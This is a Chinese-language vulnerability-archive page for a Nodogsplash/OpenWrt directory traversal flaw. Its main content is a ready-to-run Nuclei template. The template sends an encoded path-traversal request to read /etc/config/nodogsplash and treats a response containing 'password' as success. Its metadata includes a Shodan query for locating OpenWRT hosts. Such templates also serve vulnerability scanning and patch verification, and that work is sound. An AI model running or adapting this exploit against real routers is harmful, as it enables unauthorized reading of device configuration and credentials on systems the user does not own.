---
title: 'nodogsplash-lfi: Nodogsplash - Directory Traversal'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Nodogsplash
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nodogsplash-lfi.yaml
biupoc_url: https://poc.biu.life/ti/z4kNf1Qjx-CRSTyOchsMKK3VGAqwMlF76ydNiW6zIiDyyNsIHQaNGpCRJrckQKHBWxs_g26vK_OqbqzlW_11bLXz
references:
- https://github.com/nodogsplash/nodogsplash/commit/a745a5d635925d2a6f0e0530bdc0eac645b672ed
- https://github.com/nodogsplash/nodogsplash/commit/db2d6353e56be4296a9cb11e5aee016049108723
- https://github.com/nodogsplash/nodogsplash/commit/a3b96ec89fd292cff4d64a764a7ea7ff4763b40d
---

# nodogsplash-lfi: Nodogsplash - Directory Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z4kNf1Qjx-CRSTyOchsMKK3VGAqwMlF76ydNiW6zIiDyyNsIHQaNGpCRJrckQKHBWxs_g26vK_OqbqzlW_11bLXz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nodogsplash
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

Nodogsplash product was affected by a directory traversal vulnerability that also impacted the OpenWrt product. This vulnerability was addressed in Nodogsplash version 5.0.1. Exploiting this vulnerability, remote attackers could read arbitrary files from the target system.

## PoC

```yaml
id: nodogsplash-lfi

info:
  name: Nodogsplash - Directory Traversal
  author: Numan Türle
  severity: high
  description: |
    Nodogsplash product was affected by a directory traversal vulnerability that also impacted the OpenWrt product. This vulnerability was addressed in Nodogsplash version 5.0.1. Exploiting this vulnerability, remote attackers could read arbitrary files from the target system.
  impact: |
    An attacker can exploit this vulnerability to view, modify, or delete sensitive files on the system, potentially leading to unauthorized access, data leakage, or system compromise.
  remediation: Upgrade to the latest version to mitigate this vulnerability.
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2023-39120
    - https://github.com/nodogsplash/nodogsplash/commit/a745a5d635925d2a6f0e0530bdc0eac645b672ed
    - https://gist.github.com/numanturle/55cb758bacc4930a081e79c2a6a769b6
    - https://github.com/openwrt/routing/pull/997
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"OpenWRT"
  tags: lfi,openwrt,nodogsplash,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/config/nodogsplash"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "nodogsplash"
          - "password"
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f1a61ab4570a9de4ff848822418804b3a0a65907523899d231382e782f9e915d022100bca25f01e1db0443d40188a0a2df414db939fb21f595128a3726b1f37613dbda:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_nodogsplash-lfi-nodogsplash-directory-traversal.yaml`](../../pocs/2026/2026_nodogsplash-lfi-nodogsplash-directory-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nodogsplash-lfi.yaml
- https://github.com/nodogsplash/nodogsplash/commit/a745a5d635925d2a6f0e0530bdc0eac645b672ed
- https://github.com/nodogsplash/nodogsplash/commit/db2d6353e56be4296a9cb11e5aee016049108723
- https://github.com/nodogsplash/nodogsplash/commit/a3b96ec89fd292cff4d64a764a7ea7ff4763b40d
